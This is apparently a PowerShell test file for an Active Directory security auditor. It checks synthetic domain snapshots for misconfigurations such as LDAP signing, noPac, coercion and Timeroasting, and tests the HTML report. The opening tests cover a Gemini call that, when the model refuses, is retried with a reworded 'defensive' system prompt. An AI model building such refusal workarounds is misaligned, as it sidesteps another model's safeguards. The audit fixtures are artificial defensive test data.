    Assert-True ((Test-Path $defFile) -and [System.IO.File]::ReadAllText($defFile) -eq (Get-AiPasteText -UserPrompt 'input' -SystemPrompt $script:AiSystemPromptDefensive)) 'the defensive prompt actually sent is saved next to the report'
    Assert-True ($null -eq ($script:fakeBodies[0] | ConvertFrom-Json).generationConfig.temperature) 'no temperature sent (Gemini 3 default)'
    $script:fakeBodies.Clear(); $script:fakeReplies.Enqueue($okReply)
    $c2 = Invoke-AiAnalysisWithFallback -UserPrompt 'input' -ApiKey 'k' -Model 'm' -MaxAttempts 1 6>$null
    Assert-True ($c2.Variant -eq 'full' -and $script:fakeBodies.Count -eq 1 -and ($script:fakeBodies[0] | ConvertFrom-Json).system_instruction.parts[0].text -eq $script:AiSystemPrompt) 'normal answer: one call, full instructions'
    $script:fakeBodies.Clear(); $script:fakeReplies.Enqueue('{"candidates":[{"content":{"parts":[{"text":"not json"}]},"finishReason":"MAX_TOKENS"}]}')
    $c3 = Invoke-AiAnalysisWithFallback -UserPrompt 'input' -ApiKey 'k' -Model 'm' -MaxAttempts 1 6>$null
    Assert-True ($null -eq $c3.Raw -and $script:fakeBodies.Count -eq 1) 'a reply cut short is not a refusal: no retry with the other variant'
}
$allChecks = @($script:CheckCatalog.Keys) + @($script:EntraCheckCatalog.Keys)
Assert-True (@($script:RecentAttackVectors.Keys | Where-Object { $allChecks -notcontains $_ }).Count -eq 0) "recent attack vector list names only real checks (unknown: $(@($script:RecentAttackVectors.Keys | Where-Object { $allChecks -notcontains $_ }) -join ', '))"
$unnamedMitre = @(@($script:CheckCatalog.Values) + @($script:EntraCheckCatalog.Values) | ForEach-Object { "$($_.Mitre)" } | Where-Object { $_ -and -not $script:MitreTechniqueNames.ContainsKey($_) } | Sort-Object -Unique)
Assert-True ($unnamedMitre.Count -eq 0) "every MITRE ID in the catalogs has a technique name (missing: $($unnamedMitre -join ', '))"
Assert-True ($html -match '<b>Attack it enables\.</b> <a [^>]+>T1558\.003</a> Steal or Forge Kerberos Tickets: Kerberoasting<br>Seen in attacks: Kerberoasting, seen in ransomware') 'report shows the technique name and the recent attack for a check'
$ai | Add-Member -NotePropertyName AiElapsedText -NotePropertyValue '1.5s' -Force
$html2 = ConvertTo-ReportHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Split $split -Score $score -NotEvaluated @() -Comparison $null -Config $config -ToolVersion 'test' -ElapsedText '0s' -AiResult $ai
Assert-True ($html2 -match 'ai-section' -and $html2 -match 'chart-row' -and ([regex]::Matches($html2, "class='pie-chart-wrap'")).Count -ge 4) 'HTML with AI section and the donut charts'
Assert-True ($html2 -match '&middot; AI test in 1\.5s</div>') 'report header names the AI model and the Gemini time when AI ran'
# No AI: the header carries neither (the first render, before the AI step).
$htmlNoAi = ConvertTo-ReportHtml -Snapshot $demo -Index $r.Index -PrivMap $r.PrivMap -Split $split -Score $score -NotEvaluated @() -Comparison $null -Config $config -ToolVersion 'test' -ElapsedText '0s'
Assert-True ($htmlNoAi -notmatch '&middot; AI ') 'report header omits the AI model when no AI step ran'
Assert-True (([regex]::Matches($html2, "pie-chart-title'>(All accounts|Password age|Password settings|Computers by operating system|Enabled computers by activity|Groups by scope)")).Count -ge 5) 'HTML has the directory donuts (accounts, password age and settings, computers, groups)'
Assert-True (($html2 -match 'Tier 0 members \(\d+\)') -and ($html2 -match '<b>Administrator</b>')) 'attack map section lists the Tier 0 members, Administrator included'
# With a password-quality report attached, one more donut shows the weak accounts.
$snapPq = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapPq | Add-Member -NotePropertyName passwordQuality -NotePropertyValue ([PSCustomObject]@{ emptyPassword = @('temp.user'); clearTextPassword = @(); breachedPassword = @('svc_backup'); defaultOrUsernamePassword = @(); duplicatePasswordGroups = @(, @('svc_web', 'svc_app')) }) -Force
Assert-True ((Get-AdInfoChartsRow -Snapshot $snapPq -Index $r.Index) -match 'Password quality') 'password-quality donut appears when a report is attached'
Assert-True ((Get-AdInfoChartsRow -Snapshot $demo -Index $r.Index) -notmatch 'Password quality') 'no password-quality donut without a report'
Assert-True ($html2 -match 'Attack paths toward Tier 0' -and $html2 -match 'ai-script' -and $html2 -match 'Exploitability triage') 'HTML renders the new AI sections (paths, scripts, triage)'
Assert-True ($html2 -match 'chained into full compromise' -and $html2 -match 'Verdict: likely' -and $html2 -match 'from: svc_sql_admin' -and $html2 -match 'Attack vectors seen in recent attacks') 'HTML renders the compromise assessment and the recent attack vectors'
# Dashboard tab: score hero, Gemini and the map first (both collapsible), then frameworks, categories, top risks.
$dashEnd = $html2.IndexOf('id="tab-details"')
$dash = if ($dashEnd -gt 0) { $html2.Substring(0, $dashEnd) } else { '' }
Assert-True ($dash -match 'id="tab-dashboard"' -and $dash -match 'class="panel hero"' -and $dash -match 'Grade [A-F]') 'dashboard tab opens with the score hero'
$iAi = $dash.IndexOf("class='ai-details'"); $iMap = $dash.IndexOf('class="map-details"'); $iFw = $dash.IndexOf('Regulatory frameworks')
Assert-True ($iAi -gt 0 -and $iMap -gt $iAi -and $iFw -gt $iMap -and $dash -match "<details open class='ai-details'>") 'Gemini and the attack map sit above the dashboard cards, as open <details>'
Assert-True (([regex]::Matches($dash, 'class="fw-name"')).Count -eq 4 -and ([regex]::Matches($dash, 'class="panel tile"')).Count -eq @($script:CheckCatalog.Values | ForEach-Object { $_.Category } | Select-Object -Unique).Count) 'dashboard has the four framework cards and one tile per category'
$riskLinks = @([regex]::Matches($dash, "idwGo\('chk-([a-z0-9_]+)'\)") | ForEach-Object { $_.Groups[1].Value })
Assert-True ($riskLinks.Count -eq 6 -and @($riskLinks | Where-Object { $html2 -notmatch "<details class=`"check`" id=`"chk-$_`"" }).Count -eq 0) 'top risks link to checks that exist under Details'
Assert-True ($html2 -match '\.tab-pane\[hidden\] \{ display: block !important; \}' -and $html2 -match "className \+= ' js'") 'print shows both tabs; panes are hidden only by script'
# A check that could not be evaluated is never counted as clean on the framework cards.
$fwAll = ConvertTo-FrameworkCardsHtml -Catalog $script:CheckCatalog -Findings @() -NotEvaluated @()
$fwNe = ConvertTo-FrameworkCardsHtml -Catalog $script:CheckCatalog -Findings @() -NotEvaluated @($script:CheckCatalog.Keys | ForEach-Object { [PSCustomObject]@{ Type = $_ } })
Assert-True ($fwAll -match "$($script:CheckCatalog.Count) of $($script:CheckCatalog.Count) evaluated checks clean" -and $fwNe -notmatch 'evaluated checks clean' -and $fwNe -match 'not evaluated' -and $fwNe -match ">n/a<") 'framework cards leave not-evaluated checks out of the clean share'

# ------------------------------------------------------------ host / GPO
Write-Host "[host/gpo]"
Assert-True (Has $r 'ldap_signing_not_required' 'Domain Controllers' 'High') 'gpo: LDAP signing not required'
Assert-True (Has $r 'ldap_channel_binding_off' 'Domain Controllers') 'gpo: LDAP channel binding off'
Assert-True (Has $r 'ntlm_weak_lmcompat' 'Domain Controllers') 'gpo: weak LmCompatibilityLevel'
Assert-True (Has $r 'anonymous_sam_enum' 'Domain Controllers') 'gpo: anonymous SAM enumeration'
$anonDetail = @($r.Findings | Where-Object { $_.Type -eq 'anonymous_sam_enum' })[0].Detail
Assert-True ($anonDetail -match 'EveryoneIncludesAnonymous = 1' -and $anonDetail -match 'NullSessionShares = COMCFG, DFS\$' -and $anonDetail -match 'extra NullSessionPipes = BROWSER\.' -and $anonDetail -notmatch 'netlogon') "gpo: null session settings listed, default pipes skipped (got $anonDetail)"
Assert-True (Has $r 'mdns_enabled' 'Domain Controllers' 'Medium') 'gpo: mDNS not disabled'
# CIS / STIG settings read from the same security templates.
Assert-True (Has $r 'winrm_basic_auth' 'Domain Controllers' 'High') 'gpo: WinRM service allows Basic authentication (High)'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'winrm_basic_auth' -and $_.Detail -match 'Service AllowBasic = 1' -and $_.Detail -notmatch 'client side only' }).Count -eq 1) 'gpo: WinRM finding names the setting and the side'
Assert-True (Has $r 'machine_password_rotation_off' 'Domain Controllers' 'Medium') 'gpo: machine account password changes disabled'
Assert-True (Has $r 'ldap_client_signing_not_required' 'Domain Controllers' 'Medium') 'gpo: LDAP client signing set to none'
Assert-True (Has $r 'machine_inactivity_limit_missing' 'Domain Controllers' 'Low') 'gpo: no machine inactivity limit'
# Client-side WinRM only is Medium; a service that refuses Basic and a 15-minute lock are clean.
$snapWinrm = Import-ADSnapshot (Join-Path $tmp 'demo.json')
# Set on every GPO of the order, so the winning value is this one whatever the precedence.
$setOnAllGpos = {
    param($Snap, [string]$Key, [string]$Value)
    foreach ($gw in @($Snap.gpo.gpos | Where-Object { $_ -and $_.registryValues })) {
        $gw.registryValues | Add-Member -NotePropertyName $Key -NotePropertyValue $Value -Force
    }
}
& $setOnAllGpos $snapWinrm 'MACHINE\Software\Policies\Microsoft\Windows\WinRM\Service\AllowBasic' '4,0'
& $setOnAllGpos $snapWinrm 'MACHINE\Software\Policies\Microsoft\Windows\WinRM\Client\AllowBasic' '4,1'
& $setOnAllGpos $snapWinrm 'MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\InactivityTimeoutSecs' '4,900'
& $setOnAllGpos $snapWinrm 'MACHINE\System\CurrentControlSet\Services\LDAP\LDAPClientIntegrity' '4,1'
& $setOnAllGpos $snapWinrm 'MACHINE\System\CurrentControlSet\Services\Netlogon\Parameters\DisablePasswordChange' '4,0'
$rWinrm = Invoke-Analysis $snapWinrm
Assert-True (Has $rWinrm 'winrm_basic_auth' 'Domain Controllers' 'Medium') 'gpo: WinRM client-only Basic is Medium'
Assert-True (-not (Has $rWinrm 'machine_inactivity_limit_missing' 'Domain Controllers')) 'gpo: a 900-second inactivity limit is clean'
Assert-True (-not (Has $rWinrm 'ldap_client_signing_not_required' 'Domain Controllers')) 'gpo: LDAP client signing on negotiate is clean'
Assert-True (-not (Has $rWinrm 'machine_password_rotation_off' 'Domain Controllers')) 'gpo: machine password changes enabled is clean'
# A maximum age past the 30-day default is the Low side of the same check.
& $setOnAllGpos $snapWinrm 'MACHINE\System\CurrentControlSet\Services\Netlogon\Parameters\MaximumPasswordAge' '4,120'
Assert-True (Has (Invoke-Analysis $snapWinrm) 'machine_password_rotation_off' 'Domain Controllers' 'Low') 'gpo: machine password age of 120 days is Low'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'webclient_not_disabled' -and $_.Detail -match 'startup = 3' }).Count -eq 1) 'gpo: WebClient on Manual from the Default Domain Policy'
$snapWc = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapWc.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Policy' })[0].serviceStart.webclient = 4
Assert-True (-not (Has (Invoke-Analysis $snapWc) 'webclient_not_disabled' 'Domain Controllers')) 'gpo: WebClient disabled by GPO is not flagged'
$snapWcOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($gg in @($snapWcOld.gpo.gpos)) { $gg.PSObject.Properties.Remove('serviceStart') }
$rWcOld = Invoke-Analysis $snapWcOld
Assert-True (-not (Has $rWcOld 'webclient_not_disabled' 'Domain Controllers') -and @($rWcOld.NotEvaluated | Where-Object { $_.Type -eq 'webclient_not_disabled' }).Count -eq 1) 'gpo: WebClient not evaluated (and silent) on an older snapshot'
Assert-True ((Has $rWcOld 'spooler_on_dc' 'Domain Controllers') -and (Has $rWcOld 'mdns_enabled' 'Domain Controllers')) 'gpo: spooler and mDNS still evaluated on an older snapshot'
Assert-True (Has $r 'always_install_elevated' 'Default Domain Policy' 'Critical') 'gpo: AlwaysInstallElevated on both sides is Critical'
$al = @($r.Findings | Where-Object { $_.Type -eq 'gpo_autologon_password' })
Assert-True ($al.Count -eq 2 -and (Has $r 'gpo_autologon_password' 'Default Domain Policy' 'Critical') -and @($al | Where-Object { $_.Object -match '22222222' -and $_.Detail -match 'Preferences registry item' }).Count -eq 1 -and @($al | Where-Object { $_.Detail -match 'masked' }).Count -eq 0) 'gpo: autologon password from a registry value and from a GPP item, value never shown'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'wsus_http' -and $_.Detail -match 'http://wsus01\.moosebank\.local:8530' }).Count -eq 1) 'gpo: WSUS over HTTP'
Assert-True ((Has $r 'rdp_nla_disabled' 'MooseBank DC Extra' 'Medium') -and (Has $r 'rdp_restricted_admin' 'MooseBank DC Extra' 'Medium')) 'gpo: RDP without NLA and with Restricted Admin'
Assert-True ((Has $r 'credential_guard_not_configured' 'moosebank.local' 'Low') -and (Has $r 'app_control_missing' 'moosebank.local' 'Low') -and (Has $r 'force_logoff_disabled' 'moosebank.local' 'Low') -and (Has $r 'wsh_enabled' 'moosebank.local' 'Low')) 'gpo: Credential Guard, application control, force logoff and WSH not configured'
Assert-True (Has $r 'ipv6_dhcpv6_takeover' 'moosebank.local' 'Medium') 'gpo: IPv6 left on with relay targets open is Medium'
Assert-True (Has $r 'wpad_not_disabled' 'moosebank.local' 'Low') 'gpo: WPAD auto-discovery not disabled'
$snapWp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapWp.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Policy' })[0].serviceStart | Add-Member -NotePropertyName 'winhttpautoproxysvc' -NotePropertyValue 4
Assert-True (-not (Has (Invoke-Analysis $snapWp) 'wpad_not_disabled' 'moosebank.local')) 'gpo: WinHttpAutoProxySvc disabled by GPO clears the WPAD check'
$snapAd = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$ddp = @($snapAd.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Policy' })[0]
$ddp.registryValues.PSObject.Properties.Remove('USER\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated')
$ddp.registryValues | Add-Member -NotePropertyName 'MACHINE\Software\Policies\Microsoft\Windows\SrpV2\Exe\{a61c8b2c-a319-4cd0-9690-d2177cad7b51}\Value' -NotePropertyValue '1,<rule/>'
$ddp.registryValues | Add-Member -NotePropertyName 'MACHINE\Software\Policies\Microsoft\Windows\DeviceGuard\LsaCfgFlags' -NotePropertyValue '4,1'
$ddp.registryValues | Add-Member -NotePropertyName 'MACHINE\System\CurrentControlSet\Services\Tcpip6\Parameters\DisabledComponents' -NotePropertyValue '4,255'
$ddp.systemAccess = [PSCustomObject]@{ ForceLogoffWhenHourExpire = '1' }
$rAd = Invoke-Analysis $snapAd
Assert-True ((Has $rAd 'always_install_elevated' 'Default Domain Policy' 'High') -and @($rAd.Findings | Where-Object { $_.Type -eq 'always_install_elevated' })[0].Detail -match 'not exploitable on its own') 'gpo: machine side only is High'
$asf = @($r.Findings | Where-Object { $_.Type -eq 'altsecid_weak_mapping' })
Assert-True ($asf.Count -eq 1 -and $asf[0].Object -eq 'sc.bianchi' -and $asf[0].Severity -eq 'High' -and $asf[0].Detail -match 'SubjectOnly' -and $asf[0].Detail -notmatch 'IssuerSerial' -and $asf[0].Detail -match 'StrongCertificateBindingEnforcement = 1') "ESC14: weak mapping flagged, High while strong binding is relaxed by GPO (got $($asf.Detail))"
$snapAs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapAs.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Controllers Policy' })[0].registryValues.PSObject.Properties.Remove('MACHINE\System\CurrentControlSet\Services\Kdc\StrongCertificateBindingEnforcement')
Assert-True (Has (Invoke-Analysis $snapAs) 'altsecid_weak_mapping' 'sc.bianchi' 'Medium') 'ESC14: Medium under full enforcement'
foreach ($uu in @($snapAs.users)) { $uu.PSObject.Properties.Remove('altSecIdTypes') }
$rAsOld = Invoke-Analysis $snapAs
Assert-True (-not (Has $rAsOld 'altsecid_weak_mapping' 'sc.bianchi') -and @($rAsOld.NotEvaluated | Where-Object { $_.Type -eq 'altsecid_weak_mapping' }).Count -eq 1) 'ESC14: not evaluated on an older snapshot'
Assert-True (-not (Has $rAd 'app_control_missing' 'moosebank.local') -and -not (Has $rAd 'credential_guard_not_configured' 'moosebank.local') -and -not (Has $rAd 'ipv6_dhcpv6_takeover' 'moosebank.local') -and -not (Has $rAd 'force_logoff_disabled' 'moosebank.local')) 'gpo: AppLocker rules, Credential Guard, IPv6 off and force logoff clear the domain-wide checks'
$snapAdOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapAdOld.sysvol.PSObject.Properties.Remove('autologonFiles')
foreach ($gg in @($snapAdOld.gpo.gpos)) { $gg.PSObject.Properties.Remove('userPolicyRead') }
@($snapAdOld.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Policy' })[0].registryValues.PSObject.Properties.Remove('USER\Software\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated')
$rAdOld = Invoke-Analysis $snapAdOld
Assert-True (@($rAdOld.NotEvaluated | Where-Object { $_.Type -eq 'gpo_autologon_password' }).Count -eq 1 -and @($rAdOld.Findings | Where-Object { $_.Type -eq 'always_install_elevated' })[0].Detail -match 'user side was not collected') 'gpo: older snapshot: GPP autologon not evaluated, AlwaysInstallElevated says the user side is unknown'
# UAC, firewall, RDP time limits and root certificates pushed by a GPO (from ADcheck).
$uacF = @($r.Findings | Where-Object { $_.Type -eq 'uac_weakened' })
Assert-True ($uacF.Count -eq 1 -and $uacF[0].Object -eq 'Client Hardening' -and $uacF[0].Severity -eq 'High' -and $uacF[0].Detail -match 'LocalAccountTokenFilterPolicy = 1' -and $uacF[0].Detail -match 'ConsentPromptBehaviorAdmin = 0' -and $uacF[0].Detail -notmatch 'EnableLUA') "gpo: UAC weakened (LocalAccountTokenFilterPolicy High, EnableLUA = 1 not reported) (got $($uacF.Detail))"
$fwF = @($r.Findings | Where-Object { $_.Type -eq 'firewall_disabled_gpo' })
Assert-True ($fwF.Count -eq 1 -and $fwF[0].Severity -eq 'High' -and $fwF[0].Detail -match 'domain, public profiles' -and $fwF[0].Detail -notmatch 'private') "gpo: firewall off on the domain and public profiles, High (got $($fwF.Detail))"
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'rdp_session_timeout_missing' -and $_.Object -eq 'moosebank.local' -and $_.Severity -eq 'Low' -and $_.Detail -match 'MaxDisconnectionTime' -and $_.Detail -notmatch 'MaxIdleTime' }).Count -eq 1) 'gpo: disconnected RDP sessions without a limit (0 = never), idle limit set on the user side'
$trF = @($r.Findings | Where-Object { $_.Type -eq 'gpo_trusted_root_added' })
Assert-True ($trF.Count -eq 1 -and $trF[0].Object -eq 'Client Hardening' -and $trF[0].Severity -eq 'Medium' -and $trF[0].Detail -match ('E5F60718' * 5) -and $trF[0].Detail -notmatch 'D4C3B2A1') "gpo: unknown root certificate flagged, the forest root CA not (got $($trF.Detail))"
$snapGw = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$chRv = @($snapGw.gpo.gpos | Where-Object { $_.displayName -eq 'Client Hardening' })[0].registryValues
foreach ($pp in 'LocalAccountTokenFilterPolicy', 'EnableLUA') { $chRv.PSObject.Properties.Remove("MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\$pp") }
$chRv.PSObject.Properties.Remove('MACHINE\Software\Policies\Microsoft\WindowsFirewall\DomainProfile\EnableFirewall')
$chRv.'MACHINE\Software\Policies\Microsoft\Windows NT\Terminal Services\MaxDisconnectionTime' = '4,3600000'
$snapGw.adcs.caThumbprints = @($snapGw.adcs.caThumbprints) + @('E5F60718' * 5)
$rGw = Invoke-Analysis $snapGw
Assert-True ((Has $rGw 'uac_weakened' 'Client Hardening' 'Medium') -and (Has $rGw 'firewall_disabled_gpo' 'Client Hardening' 'Medium')) 'gpo: elevation without prompt alone is Medium, public profile off alone is Medium'
Assert-True (-not @($rGw.Findings | Where-Object { $_.Type -in 'rdp_session_timeout_missing', 'gpo_trusted_root_added' }).Count) 'gpo: both RDP limits set and a root published in AD: no finding'
$chRv | Add-Member -NotePropertyName 'MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\EnableLUA' -NotePropertyValue '4,0'
Assert-True (@((Invoke-Analysis $snapGw).Findings | Where-Object { $_.Type -eq 'uac_weakened' -and $_.Severity -eq 'High' -and $_.Detail -match 'EnableLUA = 0' }).Count -eq 1) 'gpo: UAC turned off is High'
$snapTrOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapTrOld.adcs.PSObject.Properties.Remove('caThumbprints')
$rTrOld = Invoke-Analysis $snapTrOld
Assert-True (-not (Has $rTrOld 'gpo_trusted_root_added' 'Client Hardening') -and @($rTrOld.NotEvaluated | Where-Object { $_.Type -eq 'gpo_trusted_root_added' }).Count -eq 1) 'gpo: root certificates not evaluated (and silent) without the CA thumbprints'
$snapTrE = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapTrE.meta.collectionErrors = @([PSCustomObject]@{ section = 'adcs.caCertificates'; message = 'Access is denied (synthetic)' })
$rTrE = Invoke-Analysis $snapTrE
Assert-True (-not (Has $rTrE 'gpo_trusted_root_added' 'Client Hardening') -and @($rTrE.NotEvaluated | Where-Object { $_.Type -eq 'gpo_trusted_root_added' }).Count -eq 1) 'gpo: CA certificate read failure: root certificates not evaluated and silent'
$snapTrN = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapTrN.adcs = [PSCustomObject]@{ collected = $false; notDeployed = $true }
$trN = @((Invoke-Analysis $snapTrN).Findings | Where-Object { $_.Type -eq 'gpo_trusted_root_added' })
Assert-True ($trN.Count -eq 1 -and $trN[0].Detail -match '^2 trusted root') 'gpo: no AD CS in the forest: every root a GPO pushes is reported'
# BitLocker recovery keys and pre-staged computers (Timeroasting).
$blF = @($r.Findings | Where-Object { $_.Type -eq 'bitlocker_key_missing' })
Assert-True ((($blF | ForEach-Object { $_.Object }) -join ',') -eq 'EVILPC$,WKS-019$,WKS-020$' -and @($blF | Where-Object { $_.Severity -ne 'Low' }).Count -eq 0) "bitlocker: active workstations without a key (stale, server, never-joined skipped) (got $(($blF | ForEach-Object { $_.Object }) -join ','))"
$snapBl = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapBl.bitlocker.computersWithKey = @()
$blN = @((Invoke-Analysis $snapBl).Findings | Where-Object { $_.Type -eq 'bitlocker_key_missing' })
Assert-True ($blN.Count -eq 1 -and $blN[0].Object -eq 'moosebank.local' -and $blN[0].Detail -match 'None of the 20 active') "bitlocker: no key anywhere is one domain finding (got $(($blN | ForEach-Object { "$($_.Object): $($_.Detail)" }) -join ' | '))"
$snapBlOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapBlOld.PSObject.Properties.Remove('bitlocker')
$rBlOld = Invoke-Analysis $snapBlOld
Assert-True (-not @($rBlOld.Findings | Where-Object { $_.Type -eq 'bitlocker_key_missing' }).Count -and @($rBlOld.NotEvaluated | Where-Object { $_.Type -eq 'bitlocker_key_missing' }).Count -eq 1) 'bitlocker: not evaluated (and silent) on an older snapshot'
$snapBlE = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapBlE.meta.collectionErrors = @([PSCustomObject]@{ section = 'bitlocker'; message = 'Access is denied (synthetic)' })
$rBlE = Invoke-Analysis $snapBlE
Assert-True (-not @($rBlE.Findings | Where-Object { $_.Type -eq 'bitlocker_key_missing' }).Count -and @($rBlE.NotEvaluated | Where-Object { $_.Type -eq 'bitlocker_key_missing' }).Count -eq 1) 'bitlocker: read failure: not evaluated and silent'
$trc = @($r.Findings | Where-Object { $_.Type -eq 'timeroast_computer_password' })
Assert-True ($trc.Count -eq 1 -and $trc[0].Object -eq 'KIOSK-PRE01$' -and $trc[0].Severity -eq 'Medium' -and -not (Has $r 'timeroast_computer_password' 'PRESTAGE01$') -and -not (Has $r 'timeroast_computer_password' 'AZUREADSSOACC$')) "timeroast: never-joined account on its creation password flagged; PASSWD_NOTREQD (own check) and the SSO account not (got $(($trc | ForEach-Object { $_.Object }) -join ','))"
$snapTr = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$kiosk = @($snapTr.computers | Where-Object { $_.samAccountName -eq 'KIOSK-PRE01$' })[0]
$kiosk.pwdLastSet = (ConvertTo-UtcDate $kiosk.whenCreated).AddDays(3).ToString('o')
Assert-True (-not (Has (Invoke-Analysis $snapTr) 'timeroast_computer_password' 'KIOSK-PRE01$')) 'timeroast: password changed after creation: no finding'
Assert-True (Has $r 'webclient_on_dc' 'dc02.moosebank.local' 'High') 'live: WebClient running on DC02 (High)'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'webclient_on_dc' }).Count -eq 1) 'live: WebClient absent on DC01 and unreadable RODC not flagged'
$snapWl = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$wl2 = @($snapWl.health.dcState | Where-Object { $_.dc -eq 'dc02.moosebank.local' })[0]; $wl2.webClientState = 'Stopped'
$wl1 = @($snapWl.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0]; $wl1.webClientStartMode = 'Disabled'; $wl1.webClientState = 'Stopped'
$rWl = Invoke-Analysis $snapWl
Assert-True ((Has $rWl 'webclient_on_dc' 'dc02.moosebank.local' 'Medium') -and -not (Has $rWl 'webclient_on_dc' 'dc01.moosebank.local')) 'live: stopped Manual WebClient is Medium, Disabled is clean'
foreach ($ws in @($snapWl.health.dcState)) { $ws.PSObject.Properties.Remove('webClientStartMode'); $ws.PSObject.Properties.Remove('webClientState') }
$rWlOld = Invoke-Analysis $snapWl
Assert-True (-not (Has $rWlOld 'webclient_on_dc' 'dc02.moosebank.local') -and @($rWlOld.NotEvaluated | Where-Object { $_.Type -eq 'webclient_on_dc' }).Count -eq 1 -and @($rWlOld.NotEvaluated | Where-Object { $_.Type -eq 'dc_low_disk' }).Count -eq 0) 'live: WebClient not evaluated on an older snapshot, other DC state checks still run'
$nbt = @($r.Findings | Where-Object { $_.Type -eq 'nbtns_enabled_dc' })
Assert-True ($nbt.Count -eq 1 -and $nbt[0].Object -eq 'dc02.moosebank.local' -and $nbt[0].Detail -match 'vmxnet3 Ethernet Adapter \(default: from DHCP\)' -and $nbt[0].Detail -notmatch 'Backup NIC') "live: NetBIOS on DC02's main adapter only (got $($nbt.Detail))"
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -in 'nbtns_enabled_dc', 'webclient_on_dc', 'dc_low_disk' }).Count -eq 0) 'live: unreachable RODC alone does not make the DC state checks partial'
$snapPart = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$p1 = @($snapPart.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0]; $p1.error = 'Access is denied.'
$rPart = Invoke-Analysis $snapPart
$partNE = @($rPart.NotEvaluated | Where-Object { $_.Type -in 'nbtns_enabled_dc', 'webclient_on_dc', 'dc_low_disk', 'dc_service_stopped' })
Assert-True ($partNE.Count -eq 4 -and @($partNE | Where-Object { $_.Reason -match 'only partly evaluated: could not read dc01\.moosebank\.local \(Access is denied\.\)' }).Count -eq 4) 'live: a DC refusing CIM marks the live checks as only partly evaluated, naming the DC'
Assert-True ((Has $rPart 'nbtns_enabled_dc' 'dc02.moosebank.local') -and (Has $rPart 'webclient_on_dc' 'dc02.moosebank.local')) 'live: the DCs that were read still produce their findings'
$snapNbOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($ns in @($snapNbOld.health.dcState)) { $ns.PSObject.Properties.Remove('netbiosAdapters') }
$rNbOld = Invoke-Analysis $snapNbOld
Assert-True (-not (Has $rNbOld 'nbtns_enabled_dc' 'dc02.moosebank.local') -and @($rNbOld.NotEvaluated | Where-Object { $_.Type -eq 'nbtns_enabled_dc' }).Count -eq 1) 'live: NetBIOS not evaluated on an older snapshot'
$np = @($r.Findings | Where-Object { $_.Type -eq 'nopac_unpatched_dc' })
Assert-True ($np.Count -eq 1 -and $np[0].Object -eq 'dc02.moosebank.local' -and $np[0].Severity -eq 'Critical' -and $np[0].Detail -match 'Build 17763\.2237, fixed from 17763\.2300') "live: noPac on DC02 (2019 before the November 2021 update), Critical with MAQ 10 (got $($np.Detail))"
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -eq 'nopac_unpatched_dc' }).Count -eq 0) 'live: noPac fully evaluated when every DC read has a known build'
$snapNp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapNp.domain.machineAccountQuota = 0
$n1 = @($snapNp.health.dcState | Where-Object { $_.dc -eq 'dc01.moosebank.local' })[0]; $n1.osBuild = '9600'; $n1.osUbr = $null
$rNp = Invoke-Analysis $snapNp
Assert-True ((Has $rNp 'nopac_unpatched_dc' 'dc02.moosebank.local' 'High') -and -not (Has $rNp 'nopac_unpatched_dc' 'dc01.moosebank.local')) 'live: noPac is High with MAQ 0; a 2012 R2 DC is not guessed'
Assert-True (@($rNp.NotEvaluated | Where-Object { $_.Type -eq 'nopac_unpatched_dc' -and $_.Reason -match 'could not be verified on dc01\.moosebank\.local \(build 9600, no update revision\)' }).Count -eq 1) 'live: noPac names the DC whose patch level is unknown'
foreach ($ns in @($snapNp.health.dcState)) { $ns.PSObject.Properties.Remove('osBuild'); $ns.PSObject.Properties.Remove('osUbr') }
$rNpOld = Invoke-Analysis $snapNp
Assert-True (-not (Has $rNpOld 'nopac_unpatched_dc' 'dc02.moosebank.local') -and @($rNpOld.NotEvaluated | Where-Object { $_.Type -eq 'nopac_unpatched_dc' }).Count -eq 1) 'live: noPac not evaluated on an older snapshot'
$co = @($r.Findings | Where-Object { $_.Type -eq 'coercion_unfiltered_dc' })
Assert-True ($co.Count -eq 1 -and $co[0].Object -eq 'dc02.moosebank.local' -and $co[0].Severity -eq 'High' -and $co[0].Detail -match 'MS-EFSR' -and $co[0].Detail -match 'MS-DFSNM' -and $co[0].Detail -match 'no RPC filter' -and $co[0].Detail -match 'LDAP signing not required' -and $co[0].Detail -match 'ESC8') "live: coercion open on DC02 with relay targets, DC01 filtered (got $($co.Detail))"
$snapCo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
